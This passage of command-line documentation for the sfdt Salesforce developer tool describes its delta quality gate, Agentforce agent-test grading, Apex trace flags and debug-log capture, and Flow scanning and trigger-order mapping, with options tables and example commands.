| `--config-file <path>` | Code Analyzer config for this run, in place of `code-analyzer.yml`. A relative path is read from the working directory, like `--target`; the file may lie in a subfolder or outside the project. It goes through the same safety check as `code-analyzer.yml` (below). A relative path **inside** the file (the value of `eslint_ignore_file`, for example) is read from the project root, wherever the file lies, not from the folder of the file as Code Analyzer reads it on its own: sfdt hands Code Analyzer the settings with `config_root` set to the project root, and a file that sets `config_root` itself is refused by the safety check. Only with `SFDT_ALLOW_UNSAFE_CONFIG=1` does Code Analyzer read the file itself, and then `config_root` is the folder of the file unless the file sets it |
| `--gate` | Run the delta quality gate (below) instead of the analyzer scripts |
| `--base <ref>` | With `--gate`: base git ref for the changed files. Without it sfdt takes `defaultBranch` from `.sfdt/config.json` on the default branch of `origin`, or that branch itself |
| `--allow-replacements` | With `--gate`: pass although `replacements` in `sfdx-project.json` or `.sf/config.json` changed since the base; review them first |
| `--baseline <file>` | With `--gate`: baseline file inside the project (default `.sfdt/quality-baseline.json`) |
| `--allow-analyzer-config` | With `--gate`: pass although `code-analyzer.yml` (or `.yaml`), or the ESLint ignore file it names, changed since the base; review it first |
| `--allow-registry-customizations` | With `--gate`: pass although `registryCustomizations` in `sfdx-project.json` changed since the base; review them first |
| `--update-baseline` | With `--gate`: write the current violations to the baseline; without `--base` this scans every package directory |
| `--severity-threshold <n>` | Fail (exit code 1) on violations of this severity or worse, `1` (Critical) to `5` (Info), and when the scan did not run. Default: `quality.severityThreshold` of `.sfdt/config.json`, else no threshold. `0` means no threshold: it turns the threshold of the config off for this run, so `sf` gets no `--severity-threshold` and neither a violation nor a scan that did not run fails the run. With `--gate` (which refuses `0`): only new violations count, the default is `3` (Moderate) and the config key is not read |
| `--pr-comment` | With `--gate`: post the summary as the sticky `quality` PR comment on GitHub, GitLab, Azure DevOps or Bitbucket |

**Delta quality gate (`--gate`).** Code Analyzer can fail a run on a severity threshold, but it has
no "new since the baseline" mode, so turning it on for an existing codebase fails every pull request
on old debt. The gate:

1. takes the files changed between `--base` (merge base with `HEAD`) and `HEAD` inside the package
   directories, as paths relative to the project root (`git diff --relative`, so a project in a
   subdirectory of its git repository works and sees only its own changes). A package directory
   that is new in `sfdx-project.json` since the base is scanned in full. A package directory
   may be written `force-app`, `./force-app`, `force-app/` or `.` (the whole project); one outside
   the project root is an error;
2. runs `sf code-analyzer run --workspace . --target <file>...` on them, in several runs when they do
   not fit on one command line;
3. compares the violations with the committed baseline file and fails (exit code 1) only on
   violations that are **new** and at or above `--severity-threshold`. A violation matches on
   engine, rule, file and message, not on its line, so moving code does not make it new; the
   baseline counts occurrences, so a second copy of a known violation is new. A file git sees as
   renamed (`git diff --name-status -M`) keeps its baseline entries under the new path, so a rename
   alone adds nothing new, and `--update-baseline` leaves no entries under the old path;
4. joins the result with the Flow engine findings on the changed flows and the coverage of the
   latest Apex test run in one record, saved raw to `logs/quality-gate-latest.json`
   (`sfdt pr comment --type quality` posts it; `--json` prints it).

A scan that cannot run (Code Analyzer missing, or no results) fails the gate rather than passing it.
So does a changed file with `*`, `?` or a backslash in its path, which Code Analyzer reads as another path, and two changed paths
that differ only in letter case, of which it scans one: rename them.
A changed link (symlink) or submodule in a package directory, or a change behind such a link that is not
scanned under its own name, also fails the gate, because Code Analyzer does not scan what is behind it; the summary and `unscannedLinks`
in `--json` name it. Commit the files themselves instead. A new or changed entry of `replacements` in `sfdx-project.json`
(or in `.sf/config.json`, which `sf` prefers), or a
change to a file it puts in place (`replaceWithFile`), fails the gate too: `sf` applies these at deploy time, so it can deploy
other code than was scanned. `changedReplacements` in `--json` lists them; after a review, pass `--allow-replacements`.
A new or changed `registryCustomizations` in `sfdx-project.json` also fails the gate: with it `sf` can deploy a file with any suffix as
Apex, which Code Analyzer does not read as Apex. After a review, pass `--allow-registry-customizations`; later changes to files with
such a suffix are still not scanned as Apex. A new, changed or deleted `code-analyzer.yml` (or `.yaml`), or ESLint ignore file it
names, fails the gate as well: `ignores`, `rules`, `suppressions` and `disable_engine` can keep the branch's own files out of the scan.
`changedAnalyzerConfig` in `--json` lists it; after a review, pass `--allow-analyzer-config`. No changed source files is a pass. Create the first baseline with
`sfdt quality --gate --update-baseline` and commit `.sfdt/quality-baseline.json`; refresh it the same
way after a deliberate clean-up. A baseline can hide old debt, so review its diff like code; the summary says when the baseline changed since the base.
Without `--base`, the config of the checked branch does not choose the base. A checkout that does not know the default
branch of `origin` (some CI checkouts) needs `--base`, or `git remote set-head origin --auto` first.
`--base` means a remote branch first, then a local branch or a tag. When these two have the same name and differ,
the gate stops: write `refs/heads/<name>` or `refs/tags/<name>`.

```bash
sfdt quality --gate --update-baseline                  # first baseline: full scan
sfdt quality --gate --base origin/main --pr-comment    # in a PR pipeline
sfdt quality --gate --severity-threshold 2 --json
```

**What the plain run does.** `sfdt quality` scans every package directory of `sfdx-project.json` (`sf code-analyzer run --workspace <project> --target <directory>...`); a package directory that does not exist is named and left out. It then prints how many violations there are at each severity (`Code Analyzer found 3 violation(s): 0 critical, 1 high, 2 moderate, 0 low, 0 info.`) and stores the result in `logs/quality-latest.json` (with a copy in `logs/quality-results/` and a row in `sfdt history`), which is what the dashboard, the VS Code extension and `sfdt_quality` read. Without a threshold the exit code does not depend on the violations. With `--severity-threshold`, or `"quality": { "severityThreshold": 2 }` in `.sfdt/config.json` (`0` or no key: off), the run exits 1 when a violation is at that severity or worse, and also when the scan did not run: a build that asked for a threshold must not pass on a scan that was skipped. The threshold is also handed to `sf code-analyzer run --severity-threshold`; sfdt reads the results file, not the exit code of `sf`, so a run that met the threshold is a scan with violations and not a failed scan.

A scan is **SKIPPED**, never clean, when Code Analyzer is not available, when it wrote no results, when its config is refused, and when no engine ran (a `--rule-selector` that matches no rule exits 0 with no violations).

**Code Analyzer engine:** `sfdt quality` runs **Salesforce Code Analyzer v5** (`sf code-analyzer run`, a just-in-time plugin that auto-installs on a modern `sf` CLI) — the only supported engine. If v5 is unavailable the scan is reported as **SKIPPED** (never a fabricated clean result). The v5 results are printed on one JSON line; the dashboard also reads them when they are indented over many lines, and output with no result is reported as **SKIPPED** with the reason, never as a pass. Install manually with `sf plugins install code-analyzer` if needed. Legacy Code Analyzer v4 support (and its `--allow-legacy-analyzer` opt-in) was removed at 1.0.

**API v67 readiness (`--api67`):** scans local Apex classes and triggers for the three changes Salesforce made at API 67.0 (Summer '26), as the Apex Developer Guide's "Apex Versioned Behavior Changes" and the Summer '26 release notes describe them: `WITH SECURITY_ENFORCED` no longer compiles (error), a class with no sharing keyword runs `with sharing` (warning), and database operations run in user mode by default, so a `without sharing` class or a trigger doing SOQL or DML should be reviewed (info). Triggers are not exempt: a live API 68.0 org (2026-12-21) showed a trigger saved at 67.0 running its SOQL in user mode and the same trigger at 66.0 in system mode. DML and `Database` methods in a trigger body were not observed there; they are expected to follow the same general 67.0 user-mode rule (seen for classes, stated by the release note), so a trigger doing only DML is flagged too. A trigger never gets the missing-sharing warning, because a trigger has no sharing keyword. Each file is judged by **its own** `apiVersion` from its `-meta.xml` (the project's `sourceApiVersion` only when a file has none), because Apex applies these changes by the version a class is saved at. The scan exits 1 only when an error is in a file saved at 67.0 or later; errors in files still saved below 67.0 are a warning to fix before raising those files' version. Each finding in `--json` carries `fileApiVersion`, `sinceApiVersion` and `applies`. The rules live in one table keyed by API version (`READINESS_RULES` in `src/lib/api-readiness.js`), so a later release's changes are new rows.

**RunRelevantTests hints (`--test-hints`):** lists the Apex test classes with neither `@IsTest(testFor='...')` nor `@IsTest(critical=true)`. When Code Analyzer v5 is installed, the check is its PMD rule `ApexUnitTestClassShouldHaveRunRelevantTestsAnnotation`, run on every package directory; when it is not installed (the check never installs it), its config is refused, the run fails, the engine of the rule did not run (Code Analyzer reports that as `UninstantiableEngineError` or `UnexpectedEngineError`, for example when it finds no Java) or its version does not have the rule, sfdt's own scanner of the `.cls` files runs instead. The output says which of the two ran (`scanner` and `scannerNote` in `--json`, next to `id`, `title`, `status`, `summary` and `findings[{name, detail}]`). Advisory: the exit code stays 0.

**ApexGuru org-side analysis:** alongside the local Code Analyzer v5 scan, `sfdt quality` asks **ApexGuru**, Salesforce's org-side performance/anti-pattern service, about your largest non-test Apex classes (up to 10), through the `apexguru` engine of Code Analyzer: `sf code-analyzer run --rule-selector apexguru --target-org <org>`, with a time limit of five minutes. ApexGuru is **license/edition-gated** and must be enabled by an org admin, so the check follows the established gated-org-check policy: with no org, an org `sf` does not know, no license, Code Analyzer not installed (the check never installs it), a scan that does not finish in time or a result without the engine's own "completed" status, it degrades to **skipped** (loudly — never a fabricated pass; Code Analyzer itself exits 0 with no violations in these cases), and findings are **warn**. It never reports `error` and it is **advisory**: whatever ApexGuru returns, the `sfdt quality` exit code stays what the local analyzers alone would produce. Results print in the CLI, feed the `--fix-plan` context, and are persisted raw to `logs/apexguru-latest.json` (archived under `logs/apexguru-results/`, indexed in `sfdt history` as type `apexguru`). A finding has `file`, `type` (the rule, e.g. `SoqlInALoop`), `line` and `description`.

**AI fix plan:** The fix plan groups issues by severity (critical, high, medium, low) and provides file locations, descriptions, and concrete code suggestions. It focuses on Salesforce-specific concerns: governor limits, CRUD/FLS enforcement, bulk-safe patterns, and test coverage gaps.


### sfdt agent-test

Runs an Agentforce agent test (`sf agent test run`) as a CI gate. Pass/fail is graded from the parsed `--json` result, never from the CLI's exit code alone: `sf agent test run` exits 0 when assertions fail (it exits 1 only for test cases that could not run). By default every test case must pass (threshold 100%); with `--threshold` a run can tolerate some failing cases, and with `--reruns` a failing case can pass on a majority of runs. A run that `sf` exits non-zero on fails whatever the pass rate, with `--threshold` too: a test case could not run, or the run itself failed. Optionally notifies configured channels and decorates the current PR.

```bash
sfdt agent-test --spec MyAgentEval
sfdt agent-test --spec MyAgentEval --org uat --wait 45
sfdt agent-test --spec MyAgentEval --threshold 80        # pass if >= 80% of cases pass
sfdt agent-test --spec MyAgentEval --notify --pr-comment
sfdt agent-test --spec MyStudioTest --test-runner agentforce-studio
sfdt agent-test --spec MyAgentEval --junit agent-test-results   # JUnit XML for the CI test report
# The CI gate: resume an unfinished run, re-run failing cases, require 80% task resolution
sfdt agent-test --spec MyStudioTest --threshold 100 --resume-attempts 2 --reruns 2 \
  --scorer-threshold task_resolution=80
```

An agent test is an `AiTestingDefinition` (the Agentforce Studio runner, which Salesforce recommends for new tests) or an `AiEvaluationDefinition` (the Testing Center runner). By default `sf` detects the runner from the definition it finds in the org; `--test-runner` names it, which you need when both types have a definition with the same API name.

**Options:**

| Option | Description |
|---|---|
| `--spec <apiName>` | **Required.** Agent test API name to run: an `AiTestingDefinition` or an `AiEvaluationDefinition` |
| `--test-runner <runner>` | `agentforce-studio` (runs an `AiTestingDefinition`) or `testing-center` (runs an `AiEvaluationDefinition`), passed to `sf agent test run --test-runner`. Default: `sf` detects it |
| `--org <alias>` | Target org (default: `config.defaultOrg`) |
| `--wait <minutes>` | Wait timeout in minutes (default: 30; the underlying command is async and sfdt waits for the result) |
| `--threshold <percent>` | Pass when the aggregate pass rate is `>=` this percent (0-100). Default 100: any failed test case fails the run. `0` accepts any pass rate; the run must still finish with test cases to grade |
| `--junit <dir>` | Also have `sf` write the result as JUnit XML into `<dir>` (`--result-format junit --output-dir <dir>`), as `<dir>/test-result-<runId>.xml`. `sf` writes it only when the run completed; sfdt prints the file name |
| `--resume-attempts <n>` | When the run is still going after `--wait`, pick it up with `sf agent test resume --job-id <id> --wait <wait>` up to `<n>` times (0-10, default 0). If it is still going after the last one, the gate fails and prints the resume command |
| `--reruns <n>` | When test cases fail (or `sf` exits non-zero), run the test up to `<n>` more times (0-9, default 0). A test case that failed on the first run passes only if it passes on more than half of the runs that produced it (a tie fails); test cases that passed on the first run keep that verdict. Use an even `<n>`: the vote then cannot tie as long as every run gives a result for the test case. A run that gives none casts no vote, so a tie, which fails, is still possible. Runs are matched on the test number: once a re-run gives a result, a test case whose `testNumber` is missing or not a number fails, even if it passed on the first run, since it cannot be matched. Runs are sequential: an org allows at most 10 agent test runs in progress |
| `--scorer-threshold <type=percent>` | Also require one scorer to pass at least `<percent>` of the test cases that use it; repeatable. `<type>` is the scorer's `evaluationType` (`task_resolution` or `evaluator.task_resolution`) or a legacy expectation name (`topic_assertion`). A scorer that is not in the results fails the gate, and a test case with no usable result counts against every scorer. Built-in scorers have fixed pass marks in the org; this sets the share of cases that must reach them |
| `--json` | Emit the verdict as one JSON envelope on stdout; progress goes to stderr. `result` holds `outcome`, `passed`, `passRate`, `runId`, `resume`, `failing`, `scorerChecks`, `votes`, `runs`, `gradedRuns`, `junitFiles` and `sf`'s `testCases` of run `runId`. Anything but a pass is an error envelope with the same fields in `data` |
| `--notify` | Dispatch an `agent-test-success` / `agent-test-failure` notification through configured channels; the message carries the pass rate and the failing test cases |
| `--pr-comment` | Post the result (pass rate, a table of failing test cases with the scorers that failed, and the JUnit file name) to the current pull request on GitHub, GitLab, Azure DevOps or Bitbucket, through the same back ends as [`sfdt pr comment`](#sfdt-pr-comment) (GitHub through the `gh` CLI, the others through their REST APIs from a CI job). Each run adds a new comment |

The pass rate is computed from the `sf agent test run --json` result (both the legacy and Agentforce Studio result shapes): a case passes when it completed, has at least one graded result, and every one of its scorer/test results passes, each read as the `sf` agent plugin reads it (for legacy results `sf` itself prints a pass percentage per category, not per case). Agentforce Studio scorer statuses are compared in any letter case (`Pass`, `pass` and `PASS` all pass), as the Salesforce CLI does. Legacy (Testing Center) results are compared exactly, as the Salesforce CLI compares them: only `PASS` passes. In a legacy result the `output_latency_milliseconds` metric never fails a case, whatever its `result` (its score is a duration with no pass mark), as in the Salesforce CLI's own results table (its JUnit report does list one with `FAILURE`), so it also shows nothing: a case with only that metric fails, and `--scorer-threshold` on it is not met. Any other legacy result that is not `PASS` fails its case, including one whose `result` is `null`, and so does a test case whose own status is something other than `COMPLETED` or `SUCCESS` (for example `ERROR`). When more than one run was graded, the PR comment says how many. A re-run that did not finish or printed no readable result casts no vote and is not counted as graded; the comment says how many such runs there were. Scorers are named by the `evaluationType` inside each `scorerResponse` (`evaluator.task_resolution` reads as `task_resolution`), not by their display name, which is what Salesforce says to rely on; a scorer without one is named by its `scorerName`.

A run that has not finished when `--wait` ends and `--resume-attempts` are used up (`sf` returns status `IN_PROGRESS` and a run id), or that returns a run id with no test case results, fails the gate. sfdt prints the run id and the command that picks it up, for example `sf agent test resume --job-id 4KB... --target-org uat`. A run whose output holds no result at all also fails, with the Salesforce CLI's own error message when there is one.

A run that `sf` exits non-zero on, or whose status is something other than `COMPLETED` or `SUCCESS`, is never evidence of a pass. With `--reruns` it votes "failed" for every test case it holds, so the gate passes only when enough other runs pass.

The statuses that count as finished, for a run and for a test case, are `COMPLETED` and `SUCCESS`, in any letter case. `sf` 2.161.16 prints `COMPLETED` for a finished run; `SUCCESS` is the Agentforce Studio API's own word for it, which `sf` does not print. A run or test case that carries no status is graded on its results (Agentforce Studio test cases have none).

`sf` 2.161.16 reports every finished Agentforce Studio run as `COMPLETED`, also one the org ended as `FAILED` or `TERMINATED`, so sfdt cannot tell such a run apart when all the test cases it returned passed.

`sfdt ci init --type agent-test` writes a pipeline that runs this gate (see [sfdt ci init](#sfdt-ci-init)).


### sfdt apex

Apex observability: manage debug **trace flags**, retrieve and **watch debug logs**, and execute **Anonymous Apex** — the debugging loop that complements `sfdt test` (which owns test execution). Debug logs and user trace flags go through the `sf apex` commands (`sf apex trace create`, `list` and `delete` for the flags). A Salesforce CLI older than 2.153.5 does not have `sf apex trace`: when it answers that the command does not exist, sfdt writes the same `TraceFlag` record through the Tooling API instead. Any other failure (the org refuses the flag, the connection is lost) is reported as it is and is not tried a second way. If the `sf apex` plugin is unavailable, commands fail with an actionable install hint (`sf plugins install @salesforce/plugin-apex`) rather than a fabricated result.

```bash
# Trace flags (mutating — they write TraceFlag records)
sfdt apex trace start                          # trace the authenticated user for 60 minutes
sfdt apex trace start --user u@x.com --duration 30
sfdt apex trace start --level SFDC_DevConsole  # use an existing DebugLevel
sfdt apex trace start --class AccountService   # set the log levels of one Apex class (see below)
sfdt apex trace start --trigger AccountTrigger
sfdt apex trace list                           # read-only
sfdt apex trace stop                           # delete the authenticated user's USER_DEBUG flags
sfdt apex trace stop --all                     # delete every USER_DEBUG flag in the org
sfdt apex trace stop --class AccountService    # delete the CLASS_TRACING flags of that class only

# Debug logs (read-only)
sfdt apex logs list --limit 10
sfdt apex logs get 07L5g00000AbCdEEAV          # print the raw body
sfdt apex logs get 07L5g00000AbCdEEAV --output debug.log
sfdt apex logs watch                           # tail new logs for 5 minutes (CI-safe default)
sfdt apex logs watch --duration 0              # until interrupted (interactive)
sfdt apex logs watch --duration 60 --max 3 --no-body

# Anonymous Apex (mutating — the code runs in the org)
sfdt apex run --file scripts/apex/reset-flags.apex
echo 'System.debug(UserInfo.getUserName());' | sfdt apex run
sfdt apex run --file scripts/apex/reset-flags.apex --debug-level DETAIL
sfdt apex run --file scripts/apex/reset-flags.apex --category-level Apex_code=FINEST --category-level Db=FINE

# Capture: run a command and keep the debug logs it left (mutating — a trace flag is created and deleted)
sfdt apex capture -- sf apex run --file scripts/apex/reset-flags.apex
sfdt apex capture --org qa --user integration@example.com --wait 30 -- npm run e2e
sfdt apex capture --json -- sf apex run test --tests AccountServiceTest --synchronous
```

**Options:**

| Option | Description |
|---|---|
| `--org <alias>` | Target org (default: `config.defaultOrg`); available on every subcommand |
| `--json` | Emit the structured JSON envelope on stdout; available on every subcommand |
| `trace start --user <username>` | Username to trace (default: the org's authenticated user) |
| `trace start --class <name>` / `--trigger <name>` | Create a `CLASS_TRACING` flag for one Apex class or trigger, in place of a user flag. One of `--user`, `--class` and `--trigger` per call |
| `trace start --duration <minutes>` | Trace window in minutes (default 60, capped at 1440 = the Salesforce 24 h limit) |
| `trace start --level <developerName>` | DebugLevel DeveloperName. Default: the sfdt-managed `SFDT_Trace`, created on demand; any other missing name is an error — sfdt never silently invents a level you named |
| `trace stop --user <username>` / `--all` | Whose USER_DEBUG flags to delete (default: the authenticated user), or all of them. Flags of another log type are left alone |
| `trace stop --class <name>` / `--trigger <name>` | Delete the `CLASS_TRACING` flags of that class or trigger, and no user flag |
| `logs list --limit <n>` / `--user <name>` | Cap the list (default 20) / only logs from one user |
| `logs get <logId> --output <file>` | Write the raw log body to a file (the file stays raw; the JSON envelope is stdout-only) |
| `logs watch --interval <seconds>` | Poll interval (default 5) |
| `logs watch --duration <seconds>` | Total watch window (default 300; `0` = until interrupted). Bounded by default so it is safe in CI |
| `logs watch --max <n>` / `--no-body` | Stop after n new logs / report metadata without fetching bodies |
| `run --file <path>` | Apex file to execute; without it, code is read from stdin (piped input) |
| `run --debug-level <level>` | Level of the debug log that comes back with the result, passed to `sf apex run`: `NONE`, `DEBUGONLY`, `DB`, `PROFILING`, `CALLOUT` or `DETAIL` |
| `run --category-level <Category=Level>` | Log level of one category of that log, passed to `sf apex run`; repeat it for more categories. Not together with `--debug-level` |
| `capture -- <command> [arguments...]` | The command to run. Everything after `--` is passed as it is and started without a shell; without `--` nothing runs |
| `capture --user <username>` | Whose logs to capture (default: the org's authenticated user) |
| `capture --level <developerName>` | DebugLevel of the trace flag sfdt creates (default `SFDT_Trace`, created on demand) |
| `capture --duration <minutes>` | Longest life of the trace flag sfdt creates (default 60). It is deleted when the command ends |
| `capture --wait <seconds>` | How long to wait for logs that arrive after the command ended (default 10; `0` reads once) |
| `capture --max <n>` | Save at most this many logs (default 20) |

**A trace flag for a class or trigger** sets the log levels of that code. It writes no log of its own: a user trace flag (`sfdt apex trace start`) is still needed to get a log. sfdt writes it through the Tooling API, because `sf apex trace create` offers only the log types `DEVELOPER_LOG` and `USER_DEBUG`, and the org accepts neither for a class or trigger (checked with Salesforce CLI 2.161.16 at API 68.0). A class or trigger of your own code wins over one of the same name in an installed package.

`trace start --json` returns `startDate` and `expirationDate` as before. sfdt computes both, since `sf apex trace create` returns only the flag's id; the org's own times can differ by a second. `trace list` shows every log type, expired flags too, the latest expiry first.

`apex run` reports the full compile/execution diagnostics (`compiled`, `compileProblem`, `exceptionMessage`, stack trace, and the debug log) and exits non-zero when the Apex failed — in `--json` mode the envelope still carries the diagnostics, so CI can branch on `result.success`.

`--debug-level` and `--category-level` change the returned log only while the user has no active trace flag. **An active trace flag wins:** the org then writes the log with the levels of the flag's debug level, whatever these two options say (checked with Salesforce CLI 2.161.16 at API 68.0). Stop the flag (`sfdt apex trace stop`) to get the levels you asked for. A level or category the Salesforce CLI does not know is refused with its message.

Only logs generated *after* `apex logs watch` starts are streamed; pre-existing logs are skipped.

**`sfdt apex capture -- <command>`** creates a `USER_DEBUG` trace flag for the user, runs the command, deletes the flag, and then saves the debug logs that user produced while the command ran, with a governor-limit summary.

- **The trace flag sfdt created is deleted when the command ends**, whether it succeeded, failed or could not be started, and before the logs are read.
  - **Signals.** The same holds after Ctrl+C (`SIGINT`), `SIGTERM`, `SIGHUP` (a closed terminal) and, except on Windows, `SIGQUIT` (Ctrl+Backslash). While the command runs, Ctrl+C reaches it from the terminal and sfdt passes the other signals on to it, then waits for it to end. A `SIGINT` sent to sfdt alone from elsewhere, while its input is a terminal, is not passed on. After such a signal no logs are collected; one that arrives while the logs are read ends the read and keeps the logs saved until then. If `sf` hangs, the third signal ends the wait for it.
  - **A create that a signal cut short** can leave a flag whose id sfdt never got. sfdt then lists the flags again and deletes the one new `USER_DEBUG` flag of that user with that debug level. It cannot tell who made that flag: one that someone else created for the same user and level in those seconds is deleted too. If there is more than one, it deletes none and says how to look for them.
  - **Output that cannot be written** (`2>&1 | head -1`, a full disk) does not stop sfdt: the command runs, the flag is deleted and the logs are saved.
  - **A flag can still be left**, for example when the delete fails twice, when the third signal ends the wait, or when sfdt is ended in a way that it does not handle, such as `SIGKILL` or another signal. `sfdt apex trace list --org <alias>` shows it, `sfdt apex trace stop --org <alias> --user <username>` deletes it, and it runs out after `--duration` minutes.
- **An active flag of the user is used and left alone**, whoever made it: sfdt creates none and deletes none. The logs then have the levels of that flag. If it runs out before the command ends, the output says so, since what ran after that left no log.
- **Which logs.** Those of the traced user that started after the command started, by the org's clock, and before sfdt read them. Everything that user did in that time is included, also from another session. Logs arrive a little after the request that wrote them, so sfdt looks for them for up to `--wait` seconds and stops earlier once it has found some and their number no longer changes. No logs is not an error.
- **Where.** `<logDir>/apex-capture/<time>-<pid>/<logId>.log` and a `summary.json` beside them (`logDir` from `.sfdt/config.json`, default `logs`). Files are readable by the owner only (`0600`, folders `0700`) and the folder gets a `.gitignore`: a debug log can hold record data. A log folder that is a link out of the project is refused.
- **Limits.** The summary gives, for each governor limit and namespace, the highest use in one log (`Number of SOQL queries: 12 out of 100`). The `SFDT_Trace` level writes these lines. A level without Apex profiling at `INFO` or finer does not; the output then says that no limits were in the log.
- **Exit code and output.** The exit code is the command's (127 when it does not exist). It is 128 plus the signal number (130 for Ctrl+C) when a signal ended the command, or stopped sfdt before the command started or while the logs were read. The command's output is passed through; sfdt writes its own lines to stderr. With `--json`, stdout holds only the envelope (`status` is the exit code; `result` has `exitCode`, `traceFlag`, `logs`, `limits`, `logDir`, and `warnings` beside it), and the command's stdout goes to stderr. An envelope that cannot be written turns an exit code of 0 into 1.

There is no MCP tool for `capture`: it would let an agent run any command.

---

### sfdt flow

Flow analyses that read the org itself, with no retrieve: every Flow with an active version is fetched through the Tooling API and run through the `@sfdt/flow-core` engine, the same engine the Chrome extension and the GUI use. For Flow files in your repository, use `sf code-analyzer run --rule-selector flow` (Salesforce Code Analyzer), which `sfdt quality` already runs.

```bash
sfdt flow scan                       # score every active Flow, write logs/flow-scan-latest.json
sfdt flow scan --json                # the report as a JSON envelope on stdout
sfdt flow scan --fail-on high        # CI gate: exit 1 when any flow has a high-severity issue
sfdt flow scan --min-score 70        # CI gate: exit 1 when any flow scores below 70
sfdt flow conflicts                  # record-triggered Flows that fire on the same object, timing and event, in order
sfdt flow map --json                 # triggered flows per object with trigger order, next runs and Flow tests
```

**Options (every subcommand):**

| Option | Description |
|---|---|
| `--org <alias>` | Target org (default: `config.defaultOrg`) |
| `--output <file>` | Where to write the report (default: `logs/flow-<subcommand>-latest.json`) |
| `--json` | Print the report as a JSON envelope on stdout instead of writing a file |
| `scan --fail-on <severity>` | Exit 1 when any flow has an issue of this severity or higher: `info`, `low`, `medium` or `high` |
| `scan --min-score <score>` | Exit 1 when any flow scores below this number (0-100) |

**CI gate.** With `--fail-on` or `--min-score` the report gains a `gate` object: `passed`, the thresholds, `checked` (how many flows were read and judged), `failures` (each flow with its score and the reasons it failed) and `unchecked` (flows the scan could not read, by name; `errors` says why). The gate fails closed: a flow that could not be read fails the gate just as a flow over the threshold does, so a scan that read no flow at all (an expired session, a missing permission) can never pass. A flow whose active version comes back without its metadata counts as unread, and with `--min-score` a flow that has no score fails. "Every flow passed" is printed only when every flow was read and at least one was checked; an org with no active flows passes with "No active flows to gate". A failed gate sets exit code 1 and, with `--json`, adds one warning per reason to the envelope (failing flows; unread flows, named); the envelope's `status` stays 0 because the scan itself ran. When listing the org's flows fails, the command fails as before (non-zero exit, error envelope). The two options can be combined.

**Rules.** Each finding carries a `ruleId` and, when Salesforce Code Analyzer's Flow engine has a rule that checks the same thing, its name in `codeAnalyzerRule`:

| sfdt rule | Severity | Code Analyzer rule |
|---|---|---|
| `FLOW_DESC_MISSING`, `ELEMENT_DESC_MISSING`, `RESOURCE_DESC_MISSING` | low | `MissingDescription` |
| `FAULT_PATH_MISSING` | medium or high | `MissingFaultHandler` |
| `DML_INSIDE_LOOP`, `QUERIES_INSIDE_LOOP` | high | `DbInLoop` |
| `HARD_CODED_ID` | high | `HardcodedId` |
| `BROAD_ENTRY_CRITERIA` | medium | `TriggerEntryCriteria` |
| `UNUSED_RESOURCE`: a variable, constant, formula, text template or choice nothing references | medium | `UnusedResource` |
| `UNREACHABLE_ELEMENT`: an element no connector path from the start reaches | low | `UnreachableElement` |
| `LOOP_MISSING_NEXT_VALUE`: a loop with no "For Each Item" connector | high | `MissingNextValueConnector` |
| `TRIGGER_SYNC_CALLOUT`: an External Services action on the path that any flow with a trigger type runs at once; one reached only from a scheduled or Run Asynchronously path is not flagged | high | `TriggerCallout` |
| `TRIGGER_WAIT_EVENT`: a wait element in any flow with a trigger type (record, schedule, platform event or other) | high | `TriggerWaitEvent` |
| `GENERIC_ELEMENT_NAMING`, `NAMING_CONVENTION_MISMATCH`, `NESTED_LOOPS`, `HIGH_DATA_OPERATION_COUNT`, `TRIGGER_TIMING_MISMATCH`, `OUTDATED_API_VERSION`, `HARD_CODED_URL`, `DEPENDENCY_INVENTORY` | varies | none |

**`sfdt flow map`.** One cross-object view of when flows run, for CI and agents (Flow Trigger Explorer shows one object at a time and has no export). It reads, through the Tooling API, each active Flow version (as `flow scan` does) and the org's `FlowTest`, `FlowTestResult`, `FlowTestCoverage` and `FlowElementTestCoverage` records, and, when there is a schedule-triggered flow, the org's time zone (`SELECT TimeZoneSidKey FROM Organization`, once). The report (`logs/flow-map-latest.json`, or stdout with `--json`) has:

| Key | Contents |
|---|---|
| `recordTriggered` | One group per object and timing (`BeforeSave`, `AfterSave`, `BeforeDelete`). Each flow carries its event, `triggerOrder` (null when unset), `orderIssue` (`unset` or `duplicate` when the group has more than one flow), its number of scheduled paths, `hasTests` and `coveragePercent`. The group lists `unsetOrder` and `duplicateOrders`. Flows are listed in the sequence Salesforce documents: values 1 to 1,000, then flows without a value, then 1,001 to 2,000, and ties by API name (sources under `sfdt flow conflicts` below). Flows without a value run by activation date, which the map does not read, so among themselves they are listed by name. That sequence is documented for before-save and after-save flows only: a `BeforeDelete` group has no documented order, and its listing says nothing about when its flows run. `apiName` is the full API name, with the namespace; ties, `unsetOrder` and `duplicateOrders` use it |
| `scheduled` | Schedule-triggered flows with frequency, start date and time, `timeZone` (the org's: Salesforce Help bases a schedule's start time on the org's default time zone; when this was checked against one org, it also refused `timeZoneSidKey` on a schedule-triggered flow, and the zone of the user who activated the flow did not count, though the saved captures do not show either) and `nextRun`: the wall-clock time in that zone (`YYYY-MM-DDTHH:mm`). "Now" is converted to that zone's wall clock first, so the answer does not depend on the time zone of the machine running sfdt, and it follows daylight-saving changes. `nextRunStatus` says how to read a null `nextRun`: `scheduled` (it is set), `none` (a one-time schedule that has passed) or `unknown` (no time zone could be read, or the zone or schedule is not valid; `nextRunUnknownReason` and `errors` say why). sfdt never guesses a zone |
| `flows` | Every active flow with `tests`: the Flow tests that target it, `activeVersion` (its version number), the newest result of each test in `latestResults` and the version that result ran on in `latestResultVersions`, the last run, and element coverage of the active version (`elementsCovered`, `elementsTotal`, `percent`). Results and coverage from another version are never shown as the active version's: `staleResults` lists tests whose newest result ran on a version other than the active one, and `staleCoverageVersions` lists the other versions that have coverage rows when the active version has none (coverage rows stay on the version a run wrote them for, so they point at an obsolete version once a new one is activated; seen in the org check, not in the saved captures). The text report says the same on each flow's line. `tests` is null (unknown, not absent) when the org's Flow tests could not be listed, and also for every flow when one Flow test could not be read (or came back without the flow it tests) and no test result names its flow, because that test could target any of them. `tests.unknown` lists what could not be read in full for that flow: `results` (`latestResults` is null when the results could not be read at all), `resultVersions` (the version a newest result ran on, or the active version, is not known) and `coverage`; an empty or null value there means unknown, not "never run" or "no coverage" |
| `summary` | Counts, including groups with unset or duplicate order and flows with and without tests |
| `errors` | Every query that failed, with its source; the rest of the map is still built |

